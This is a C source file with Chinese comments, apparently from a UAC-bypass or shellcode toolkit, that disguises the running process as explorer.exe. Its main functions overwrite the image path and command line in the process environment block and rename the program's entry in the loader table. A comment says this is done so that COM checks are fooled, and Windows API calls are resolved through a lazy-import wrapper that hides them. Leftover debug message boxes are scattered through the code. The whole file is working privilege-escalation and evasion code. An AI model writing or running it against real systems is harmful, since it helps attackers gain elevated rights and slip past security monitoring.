#include "uac_process_masquerade.h"
#include "../shellcode.h"
#include <winternl.h>

//=============================================================================
// LDR 数据结构定义
//=============================================================================
// winternl.h 中的 _LDR_DATA_TABLE_ENTRY 可能只是前向声明（不完整类型）
// 我们需要完整的定义来访问 BaseDllName 和 FullDllName 字段
// 使用条件编译避免重定义错误

#ifndef _LDR_DATA_TABLE_ENTRY_DEFINED
#define _LDR_DATA_TABLE_ENTRY_DEFINED

// 如果系统定义不完整，我们定义自己的完整结构
// 注意：这个结构必须与 Windows 内核中的实际结构匹配
typedef struct _LDR_DATA_TABLE_ENTRY_FULL {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
    // ... 后面还有其他字段，但我们只需要这些
} LDR_DATA_TABLE_ENTRY_FULL, *PLDR_DATA_TABLE_ENTRY_FULL;

// 使用宏来统一类型名
#define PLDR_DATA_TABLE_ENTRY_ACCESS PLDR_DATA_TABLE_ENTRY_FULL
#define LDR_DATA_TABLE_ENTRY_ACCESS LDR_DATA_TABLE_ENTRY_FULL

#else
// 如果系统已经定义了完整结构，直接使用
#define PLDR_DATA_TABLE_ENTRY_ACCESS PLDR_DATA_TABLE_ENTRY
#define LDR_DATA_TABLE_ENTRY_ACCESS LDR_DATA_TABLE_ENTRY
#endif

//=============================================================================
// NT API 函数指针类型
//=============================================================================

typedef NTSTATUS (NTAPI *pfnNtAllocateVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

typedef NTSTATUS (NTAPI *pfnNtFreeVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    PSIZE_T RegionSize,
    ULONG FreeType
);

typedef VOID (NTAPI *pfnRtlInitUnicodeString)(
    PUNICODE_STRING DestinationString,
    PCWSTR SourceString
);

// LdrEnumerateLoadedModules 的函数签名
// 注意：回调函数参数使用 PVOID，然后在内部转换为正确的类型
typedef NTSTATUS (NTAPI *pfnLdrEnumerateLoadedModules)(
    ULONG Flags,
    PVOID Callback,  // 回调函数指针（PVOID 类型）
    PVOID Context
);

typedef VOID (NTAPI *pfnRtlAcquirePebLock)(VOID);
typedef VOID (NTAPI *pfnRtlReleasePebLock)(VOID);

// 辅助宏
#ifndef PAGE_SIZE
#define PAGE_SIZE 0x1000
#endif

#ifndef NtCurrentProcess
#define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)
#endif

#ifndef NtCurrentPeb
#ifdef _M_X64
#define NtCurrentPeb() ((PPEB)__readgsqword(0x60))
#else
#define NtCurrentPeb() ((PPEB)__readfsdword(0x30))
#endif
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

// 全局变量
static pfnNtAllocateVirtualMemory g_NtAllocateVirtualMemory = NULL;
static pfnNtFreeVirtualMemory g_NtFreeVirtualMemory = NULL;
static pfnRtlInitUnicodeString g_RtlInitUnicodeString = NULL;
static pfnLdrEnumerateLoadedModules g_LdrEnumerateLoadedModules = NULL;
static pfnRtlAcquirePebLock g_RtlAcquirePebLock = NULL;
static pfnRtlReleasePebLock g_RtlReleasePebLock = NULL;

// 进程伪装备份结构
typedef struct _MASQUERADE_BACKUP {
    PWSTR ImagePathName;
    PWSTR CommandLine;
    PVOID ExplorerPath;
    PWSTR LdrFullDllName;
    PWSTR LdrBaseDllName;
    BOOL Active;
} MASQUERADE_BACKUP, *PMASQUERADE_BACKUP;

//MASQUERADE_BACKUP g_Backup = { 0 };
SC_EXPORT_DATA(MASQUERADE_BACKUP, g_Backup)
/*
* InitializeNtFunctions
*
* 功能：初始化 NT API 函数指针
*
*/
static BOOL InitializeNtFunctions(VOID)
{
    static BOOL initialized = FALSE;
    
    if (initialized)
        return TRUE;
    
    HMODULE hNtdll = LI_FN(GetModuleHandleW)(L"ntdll.dll");
    if (hNtdll == NULL)
        return FALSE;
    
    g_NtAllocateVirtualMemory = (pfnNtAllocateVirtualMemory)
        LI_FN(GetProcAddress)(hNtdll, "NtAllocateVirtualMemory");
    
    g_NtFreeVirtualMemory = (pfnNtFreeVirtualMemory)
        LI_FN(GetProcAddress)(hNtdll, "NtFreeVirtualMemory");
    
    g_RtlInitUnicodeString = (pfnRtlInitUnicodeString)
        LI_FN(GetProcAddress)(hNtdll, "RtlInitUnicodeString");
    
    g_LdrEnumerateLoadedModules = (pfnLdrEnumerateLoadedModules)
        LI_FN(GetProcAddress)(hNtdll, "LdrEnumerateLoadedModules");
    
    g_RtlAcquirePebLock = (pfnRtlAcquirePebLock)
        LI_FN(GetProcAddress)(hNtdll, "RtlAcquirePebLock");
    
    g_RtlReleasePebLock = (pfnRtlReleasePebLock)
        LI_FN(GetProcAddress)(hNtdll, "RtlReleasePebLock");
    
    if (g_NtAllocateVirtualMemory == NULL ||
        g_NtFreeVirtualMemory == NULL ||
        g_RtlInitUnicodeString == NULL ||
        g_LdrEnumerateLoadedModules == NULL ||
        g_RtlAcquirePebLock == NULL ||
        g_RtlReleasePebLock == NULL)
    {
        return FALSE;
    }
    
    initialized = TRUE;
    return TRUE;
}

//=============================================================================
// LDR 枚举回调
//=============================================================================

/*
* LdrEnumModulesCallback
*
* 功能：LdrEnumerateLoadedModules 的回调函数，用于修改加载器表中的模块名称
*
* 参数：
*   DataTableEntry - LDR 数据表项
*   Context - 上下文（TRUE=恢复，FALSE=伪装）
*   StopEnumeration - 是否停止枚举
*/
// LDR 回调函数类型定义
// LdrEnumerateLoadedModules 的回调函数签名
typedef VOID (NTAPI *PLDR_ENUM_CALLBACK)(
    _In_ PLDR_DATA_TABLE_ENTRY_ACCESS DataTableEntry,
    _In_ PVOID Context,
    _Inout_ PBOOLEAN StopEnumeration
);

// LDR 回调函数实现
static VOID NTAPI LdrEnumModulesCallback(
    _In_ PLDR_DATA_TABLE_ENTRY_ACCESS DataTableEntry,
    _In_ PVOID Context,
    _Inout_ PBOOLEAN StopEnumeration
)
{
    PVOID imageBase;
    PWSTR fullDllName, baseDllName;
    BOOL restore = (BOOL)(ULONG_PTR)Context;

    // 获取当前进程的 ImageBase（主可执行文件的加载基址）
    imageBase = LI_FN(GetModuleHandleW)((LPCTSTR)NULL);

	LI_FN(MessageBoxW)(HWND(0), (WCHAR*)g_Backup.ExplorerPath, (LPCWSTR)0, 0);
    // 只修改主程序的模块表项（DllBase 等于 ImageBaseAddress）
    if (DataTableEntry->DllBase == imageBase) {
        
        if (restore) {
            MsgPrint("restore");
            // 恢复：从备份中取出原始名称
            fullDllName = g_Backup.LdrFullDllName;
            baseDllName = g_Backup.LdrBaseDllName;
        }
		else {
			MsgPrint("伪装");
			LI_FN(MessageBoxW)(HWND(0), (WCHAR*)g_Backup.ExplorerPath, (LPCWSTR)0, 0);
            // 伪装：备份原始名称，并替换为 explorer.exe
            g_Backup.LdrBaseDllName = DataTableEntry->BaseDllName.Buffer;
            g_Backup.LdrFullDllName = DataTableEntry->FullDllName.Buffer;
			fullDllName = (PWSTR)g_Backup.ExplorerPath;
			LI_FN(MessageBoxW)(HWND(0), fullDllName, (LPCWSTR)0, 0);
			LI_FN(MessageBoxW)(HWND(0), (WCHAR*)g_Backup.ExplorerPath, (LPCWSTR)0, 0);
            baseDllName = (PWSTR)L"explorer.exe";
        }

        // 修改 LDR 表中的名称
        g_RtlInitUnicodeString(&DataTableEntry->FullDllName, fullDllName);
        g_RtlInitUnicodeString(&DataTableEntry->BaseDllName, baseDllName);
        *StopEnumeration = TRUE;
        MsgPrint("最终:");
		LI_FN(MessageBoxW)(HWND(0), DataTableEntry->FullDllName.Buffer, (LPCWSTR)0, 0);
		LI_FN(MessageBoxW)(HWND(0), DataTableEntry->BaseDllName.Buffer, (LPCWSTR)0, 0);
    }
    else {
        *StopEnumeration = FALSE;
    }
}

/*
* MasqueradeAsExplorer
*
* 功能：将当前进程伪装为 explorer.exe
*
* 🔑 关键：必须同时修改 PEB 和 LDR 表，COM 系统会检查两处
*/
BOOL MasqueradeAsExplorer()
{
    PPEB peb;
    NTSTATUS status;
    SIZE_T regionSize;
    WCHAR explorerPath[MAX_PATH];
    WCHAR* pExplorerPath = NULL;

    // 如果已经处于伪装状态，直接返回
    if (g_Backup.Active) {
        return TRUE;
    }

    // 初始化 NT API
    if (!InitializeNtFunctions()) {
        return FALSE;
    }
    MsgPrint("11");
    // 获取 PEB
#if defined(_M_X64) || defined(__x86_64__)
    // x64: PEB 在 GS 段寄存器偏移 0x60
    peb = (PPEB)__readgsqword(0x60);
#else
    // x86: PEB 在 FS 段寄存器偏移 0x30
    peb = (PPEB)__readfsdword(0x30);
#endif

	MsgPrint("22");
    if (peb == NULL || peb->ProcessParameters == NULL) {
        return FALSE;
    }

    // 1. 分配内存存储 explorer.exe 路径
    regionSize = PAGE_SIZE;
    status = g_NtAllocateVirtualMemory(
        NtCurrentProcess(),
        (PVOID*)&pExplorerPath,
        0,
        &regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE);

    if (!NT_SUCCESS(status)) {
        return FALSE;
    }

    // 2. 构建 explorer.exe 完整路径
    if (LI_FN(GetWindowsDirectoryW)(explorerPath, MAX_PATH) == 0) {
        g_NtFreeVirtualMemory(
            NtCurrentProcess(),
            (PVOID*)&pExplorerPath,
            &regionSize,
            MEM_RELEASE);
        return FALSE;
    }

	MsgPrint("检测点");
	LI_FN(MessageBoxW)(HWND(0), explorerPath, (LPCWSTR)0, 0);
	LI_FN(wcscat)((wchar_t*)explorerPath, (wchar_t const*)L"\\explorer.exe");
	LI_FN(MessageBoxW)(HWND(0), explorerPath, (LPCWSTR)0, 0);
	LI_FN(wcscpy)(pExplorerPath, explorerPath);
	LI_FN(MessageBoxW)(HWND(0), pExplorerPath, (LPCWSTR)0, 0);

    // 3. 备份原始进程信息
    g_Backup.ImagePathName = peb->ProcessParameters->ImagePathName.Buffer;
    g_Backup.CommandLine = peb->ProcessParameters->CommandLine.Buffer;
	g_Backup.ExplorerPath = pExplorerPath;
	LI_FN(MessageBoxW)(HWND(0), (WCHAR*)g_Backup.ExplorerPath, (LPCWSTR)0, 0);

    // 4. 🔒 获取 PEB 锁（线程安全）
    g_RtlAcquirePebLock();

    // 5. 修改 PEB 中的进程信息
    g_RtlInitUnicodeString(&peb->ProcessParameters->ImagePathName, pExplorerPath);
    g_RtlInitUnicodeString(&peb->ProcessParameters->CommandLine, L"explorer.exe");
    // 6. 🔓 释放 PEB 锁
    g_RtlReleasePebLock();

    // 7. 🔑 关键：修改 LDR 加载器表中的模块名称
    //    COM 系统会检查这个表！
	// 注意：需要将回调函数转换为 PVOID 以匹配函数签名
	LI_FN(MessageBoxW)(HWND(0), (WCHAR*)g_Backup.ExplorerPath, (LPCWSTR)0, 0);
    g_LdrEnumerateLoadedModules(0, (PVOID)LdrEnumModulesCallback, (PVOID)FALSE);

    // 8. 标记为已伪装
    g_Backup.Active = TRUE;

    return TRUE;
}

/*
* RestoreProcessIdentity
*
* 功能：恢复进程的真实身份
*
*/
BOOL RestoreProcessIdentity(VOID)
{
    PPEB peb;
    SIZE_T regionSize;

    // 如果没有处于伪装状态，直接返回
    if (!g_Backup.Active) {
        return TRUE;
    }

    // 初始化 NT API（防止直接调用 Restore）
    if (!InitializeNtFunctions()) {
        return FALSE;
    }

    // 获取 PEB
#if defined(_M_X64) || defined(__x86_64__)
    peb = (PPEB)__readgsqword(0x60);
#else
    peb = (PPEB)__readfsdword(0x30);
#endif

    if (peb == NULL || peb->ProcessParameters == NULL) {
        return FALSE;
    }

    // 检查备份是否有效
    if (g_Backup.ImagePathName == NULL) {
        return FALSE;
    }

    // 1. 🔒 获取 PEB 锁
    g_RtlAcquirePebLock();

    // 2. 恢复原始的 ImagePathName 和 CommandLine
    g_RtlInitUnicodeString(&peb->ProcessParameters->ImagePathName, g_Backup.ImagePathName);
    g_RtlInitUnicodeString(&peb->ProcessParameters->CommandLine, g_Backup.CommandLine);

    // 3. 🔓 释放 PEB 锁
    g_RtlReleasePebLock();

    // 4. 恢复 LDR 加载器表中的模块名称
    g_LdrEnumerateLoadedModules(0, (PVOID)LdrEnumModulesCallback, (PVOID)TRUE);

    // 5. 释放之前分配的内存
    if (g_Backup.ExplorerPath) {
        regionSize = 0;
        g_NtFreeVirtualMemory(
            NtCurrentProcess(),
            &g_Backup.ExplorerPath,
            &regionSize,
            MEM_RELEASE);
    }

    // 6. 清空备份
    g_Backup.ImagePathName = NULL;
    g_Backup.CommandLine = NULL;
    g_Backup.ExplorerPath = NULL;
    g_Backup.LdrFullDllName = NULL;
    g_Backup.LdrBaseDllName = NULL;
    g_Backup.Active = FALSE;

    return TRUE;
}

/*
* IsMasqueradeActive
*
* 功能：检查进程伪装是否处于活动状态
*
*/
BOOL IsMasqueradeActive(VOID)
{
    return g_Backup.Active;
}

